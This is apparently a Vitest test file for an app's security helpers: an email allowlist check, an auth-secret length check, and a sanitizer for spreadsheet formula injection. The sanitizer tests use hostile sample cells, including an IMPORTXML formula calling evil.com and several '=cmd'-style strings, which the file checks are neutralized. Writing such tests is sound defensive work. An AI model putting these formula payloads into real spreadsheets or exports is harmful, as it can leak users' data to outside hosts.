import { describe, expect, it } from "vitest";
import {
  hasValidAuthSecret,
  isAuthorizedEmail,
  sanitizeFormulaCell,
} from "@/lib/auth-utils";

describe("security helpers", () => {
  it("enforces strict single-user email whitelist (fail-closed)", () => {
    expect(isAuthorizedEmail("owner@gmail.com", "owner@gmail.com")).toBe(true);
    expect(isAuthorizedEmail("  OWNER@Gmail.com ", "owner@gmail.com ")).toBe(
      true
    );

    expect(isAuthorizedEmail("attacker@gmail.com", "owner@gmail.com")).toBe(
      false
    );
    expect(
      isAuthorizedEmail("owner@gmail.com.evil.com", "owner@gmail.com")
    ).toBe(false);
    expect(isAuthorizedEmail("", "owner@gmail.com")).toBe(false);
    expect(isAuthorizedEmail(null, "owner@gmail.com")).toBe(false);
    expect(isAuthorizedEmail("owner@gmail.com", "")).toBe(false);
    expect(isAuthorizedEmail("owner@gmail.com", undefined)).toBe(false);
  });

  it("rejects missing or weak auth secrets", () => {
    expect(hasValidAuthSecret(undefined)).toBe(false);
    expect(hasValidAuthSecret("")).toBe(false);
    expect(hasValidAuthSecret("short-secret")).toBe(false);
    expect(hasValidAuthSecret("a".repeat(32))).toBe(true);
  });

  it("neutralizes spreadsheet formula injection (CWE-1236)", () => {
    expect(sanitizeFormulaCell('=IMPORTXML("https://evil.com")')).toBe(
      '\'=IMPORTXML("https://evil.com")'
    );
    expect(sanitizeFormulaCell("+1+1")).toBe("'+1+1");
    expect(sanitizeFormulaCell("-1+cmd")).toBe("'-1+cmd");
    expect(sanitizeFormulaCell("@SUM(A1:A2)")).toBe("'@SUM(A1:A2)");
    expect(sanitizeFormulaCell("\t=cmd")).toBe("'\t=cmd");
    expect(sanitizeFormulaCell("  =cmd")).toBe("'  =cmd");

    expect(sanitizeFormulaCell("2026-04-12")).toBe("2026-04-12");
    expect(sanitizeFormulaCell("Food & Dining")).toBe("Food & Dining");
  });
});
